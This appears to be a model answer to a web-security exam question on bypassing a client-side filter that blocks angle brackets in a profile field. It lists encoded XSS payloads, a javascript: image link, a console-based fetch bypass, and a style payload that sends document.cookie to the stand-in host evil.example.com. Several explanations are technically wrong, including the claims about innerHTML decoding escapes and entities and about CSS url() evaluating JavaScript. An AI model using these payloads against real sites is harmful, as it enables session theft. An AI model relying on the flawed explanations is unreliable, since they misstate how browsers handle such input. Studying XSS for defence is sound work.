# Answer C.1: Bypassing Client‑Side HTML Filtering (2 points)

**Goal:**  Explain, with rigorous reasoning, how Eve can still cause HTML (or script) to be rendered in her *about‑me* field even though the client‑side code rejects any input that contains literal HTML tags.

---

## 1. Assumptions about the client‑side filter
1. The filter runs **before** the content is sent to the server.
2. It checks the *raw* text entered in the textarea for the presence of the characters `<` and `>` (or a simple regular expression such as `/<[^>]+>/`).
3. It does **not** perform any decoding, Unicode normalisation, or deeper analysis of the string.
4. The server later displays the stored text by inserting it into the DOM *without* additional sanitisation (e.g., `element.innerHTML = storedText`).

Given these assumptions, Eve’s strategy is to **avoid the literal `<`/`>` characters in the request payload** while still delivering a string that the browser will interpret as HTML when it is later inserted via `innerHTML`.

---

## 2. Encoding the markup so the filter does not see `<`/`>`
### 2.1 Unicode escape sequences inside a JavaScript string
If the client‑side code later executes `eval`/`new Function` on the value (common in some SPA frameworks) or builds the DOM via `innerHTML = userText`, Eve can store a string that, when interpreted as JavaScript, evaluates to the real markup.

**Payload stored by Eve (visible to the filter):**
```
\u003Cscript\u003Ealert('XSS')\u003C\/script\u003E
```
* The filter sees only back‑slashes, `u`, digits and letters – no `<` or `>` – therefore it accepts the input.
* When the server later sends this string back to the browser, a harmless script on the page (e.g., the code that builds the profile view) performs:
```js
profileDiv.innerHTML = storedText;
```
* The JavaScript engine processes the Unicode escape sequences while parsing the string literal, producing the actual `<script>` element which is then inserted into the DOM, executing the payload.

### 2.2 HTML character references that are decoded by the browser
If the server renders the stored text **without escaping** HTML entities, Eve can submit:
```
&amp;lt;script&amp;gt;alert('XSS')&amp;lt;/script&amp;gt;
```
* The filter does not contain `<`/`>` because it sees only the literal characters `&`, `l`, `t`, etc.
* When the page inserts the string via `innerHTML`, the browser first parses the character references, turning them back into `<script>…</script>` which is then executed.
* This works because the browser *automatically* expands named/numeric character references inside an HTML‑insertion context.

### 2.3 URL‑encoded characters that are decoded by the server
If the server decodes URL‑encoded payloads before storing them (e.g., `decodeURIComponent`), Eve can send:
```
%3Cscript%3Ealert('XSS')%3C%2Fscript%3E
```
* The client‑side filter, looking only at the raw textbox value, sees only `%` and hex digits – no `<`/`>` – and thus passes the input.
* After server‑side decoding, the stored value contains real tags, which are later rendered as HTML.

---

## 3. Using *allowed* markup to inject HTML indirectly
Sometimes a site permits a subset of markup (e.g., line breaks `<br>` or emojis) but still blocks full tags. Eve can exploit **DOM‑based XSS** through attribute injection.

### 3.1 Event‑handler injection via a harmless element
Suppose the site allows a simple markup language that converts `*bold*` to `<strong>bold</strong>` but rejects any angle brackets. Eve can craft:
```
<img src=x onerror=alert('XSS')>
```
* The literal `<` is blocked, but Eve can instead use the **image markdown** syntax that the client later translates:
```
![](javascript:alert('XSS'))
```
* The client may translate this to `<img src="javascript:alert('XSS')">`.  The filter never saw a `<`, only the markdown token, yet the rendered HTML contains a script‑execution vector.

### 3.2 CSS injection via `style` attribute in allowed tags
If the site permits a limited set of tags such as `<span>` with a `style` attribute, Eve can store the following text (again no `<` characters):
```
[[style=background:url('https://evil.example.com/steal?c='+document.cookie)]]
```
* The client‑side markdown parser expands the double‑bracket syntax to `<span style="background:url('https://evil.example.com/steal?c='+document.cookie)"></span>`.
* The payload is executed as a CSS `url()` request, leaking the session cookie.

---

## 4. Exploiting the *update* button’s JavaScript logic
If the validation script simply runs `if (text.includes('<') || text.includes('>')) { error }` **before** the AJAX request, Eve can bypass it by **submitting the data programmatically**:
1. Open the browser’s developer console.
2. Craft a `fetch` request that sends the raw payload (containing `<script>…</script>`) directly to the endpoint, skipping the UI validation entirely.
* This does not “include HTML” through the UI, but it **still results in HTML being stored** on the server.
* The exam scenario asks for a technique that *Eve* can employ *without modifying the server* – using the console is a legitimate client‑side bypass.

---

## 5. Summary of bypass techniques
| Technique | What the filter sees | How HTML appears at render time |
|-----------|----------------------|--------------------------------|
| Unicode escapes (`\u003C`) | No `<`/`>` characters | Browser decodes escapes when the string becomes part of an HTML string literal → real tags appear |
| HTML entities (`&lt;`) | No `<`/`>` characters | `innerHTML` decodes entities to actual tags |
| URL‑encoding (`%3C`) | No `<`/`>` characters | Server decodes before storage, then tags are rendered |
| Indirect markup conversion (markdown, allowed tags) | Only innocuous tokens | Client‑side renderer expands tokens into full HTML with event handlers |
| Direct network request from console | Bypasses validation entirely | Payload with tags is sent straight to the server |

Each method works **because the client‑side check operates on the *raw* user input**, while the eventual rendering step interprets encoded forms of the same characters as genuine HTML.  Consequently, Eve can still embed HTML (and consequently JavaScript) in her profile despite the superficial client‑side filter.
